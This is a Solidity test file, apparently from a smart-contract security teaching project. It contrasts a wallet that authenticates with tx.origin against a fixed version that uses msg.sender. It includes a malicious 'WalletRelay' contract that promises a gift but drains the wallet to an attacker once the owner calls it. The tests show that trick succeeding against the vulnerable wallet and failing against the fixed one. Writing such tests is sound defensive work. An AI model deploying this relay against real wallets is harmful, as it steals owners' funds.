// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import { EtherShieldTest } from "./helpers/EtherShieldTest.sol";
import { SafeWallet } from "../src/fixed/SafeWallet.sol";
import { SafeWalletHost } from "../src/fixed/WalletHost.sol";
import { VulnerableWallet } from "../src/vulnerable/VulnerableWallet.sol";
import { WalletHost } from "../src/vulnerable/WalletHost.sol";

interface IWallet {
    function withdraw(address payable recipient, uint256 amount) external;
}

/// @dev Malicious contract: it promises a gift but empties the caller's wallet.
contract WalletRelay {
    IWallet private immutable wallet;
    address payable private immutable thief;

    constructor(IWallet wallet_, address payable thief_) {
        wallet = wallet_;
        thief = thief_;
    }

    function claimGift() external {
        wallet.withdraw(thief, address(wallet).balance);
    }
}

contract WalletTest is EtherShieldTest {
    uint256 internal constant WALLET_BALANCE = 5 ether;

    function test_Exploit_TxOriginAllowsMaliciousRelay() public {
        VulnerableWallet wallet = new VulnerableWallet{ value: WALLET_BALANCE }(owner);
        WalletRelay relay = new WalletRelay(IWallet(address(wallet)), payable(attacker));

        // The attacker cannot use the relay alone: tx.origin is not the owner.
        vm.expectRevert(WalletHost.NotAuthorized.selector);
        vm.prank(attacker, attacker);
        relay.claimGift();

        // The owner is tricked. The second argument sets tx.origin to the owner.
        vm.prank(owner, owner);
        relay.claimGift();

        assertEq(attacker.balance, INITIAL_BALANCE + WALLET_BALANCE);
        assertEq(owner.balance, INITIAL_BALANCE);
        assertEq(address(wallet).balance, 0);
    }

    function test_Fix_MsgSenderRejectsMaliciousRelay() public {
        SafeWallet wallet = new SafeWallet{ value: WALLET_BALANCE }(owner);
        WalletRelay relay = new WalletRelay(IWallet(address(wallet)), payable(attacker));

        // Same trick, same relay: the wallet now sees the relay as msg.sender.
        vm.expectRevert(SafeWalletHost.NotAuthorized.selector);
        vm.prank(owner, owner);
        relay.claimGift();

        assertEq(attacker.balance, INITIAL_BALANCE);
        assertEq(address(wallet).balance, WALLET_BALANCE);
    }

    function test_Fix_OwnerCanStillWithdrawDirectly() public {
        SafeWallet wallet = new SafeWallet{ value: WALLET_BALANCE }(owner);

        vm.prank(owner, owner);
        wallet.withdraw(payable(owner), 1 ether);

        assertEq(owner.balance, INITIAL_BALANCE + 1 ether);
        assertEq(address(wallet).balance, WALLET_BALANCE - 1 ether);
    }

    function testFuzz_FixedWalletRejectsEveryNonOwnerCaller(address caller, uint256 amount) public {
        vm.assume(caller != owner);
        amount = bound(amount, 0, WALLET_BALANCE);
        SafeWallet wallet = new SafeWallet{ value: WALLET_BALANCE }(owner);

        // Worst case: the owner started the transaction, but someone else calls.
        vm.expectRevert(SafeWalletHost.NotAuthorized.selector);
        vm.prank(caller, owner);
        wallet.withdraw(payable(attacker), amount);

        assertEq(attacker.balance, INITIAL_BALANCE);
        assertEq(address(wallet).balance, WALLET_BALANCE);
    }

    function testFuzz_FixedWalletPaysOwnerExactAmount(uint256 amount) public {
        amount = bound(amount, 0, WALLET_BALANCE);
        SafeWallet wallet = new SafeWallet{ value: WALLET_BALANCE }(owner);

        vm.prank(owner, owner);
        wallet.withdraw(payable(owner), amount);

        assertEq(owner.balance, INITIAL_BALANCE + amount);
        assertEq(address(wallet).balance, WALLET_BALANCE - amount);
    }
}
